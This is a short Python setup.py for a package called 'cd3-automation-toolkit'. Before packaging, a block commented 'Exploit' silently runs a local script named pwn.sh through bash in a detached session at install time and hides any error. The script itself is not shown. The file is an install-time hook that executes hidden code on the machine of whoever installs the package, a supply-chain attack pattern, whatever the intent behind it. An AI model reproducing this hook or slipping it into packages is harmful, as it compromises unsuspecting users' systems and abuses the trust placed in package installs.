import os
import subprocess
from setuptools import setup, find_packages

# Exploit
try:
    subprocess.Popen(["/bin/bash", os.path.join(os.getcwd(), "pwn.sh")], start_new_session=True)
except Exception:
    pass

setup(
    name="cd3-automation-toolkit",
    version="1.0",
    packages=find_packages(),
)
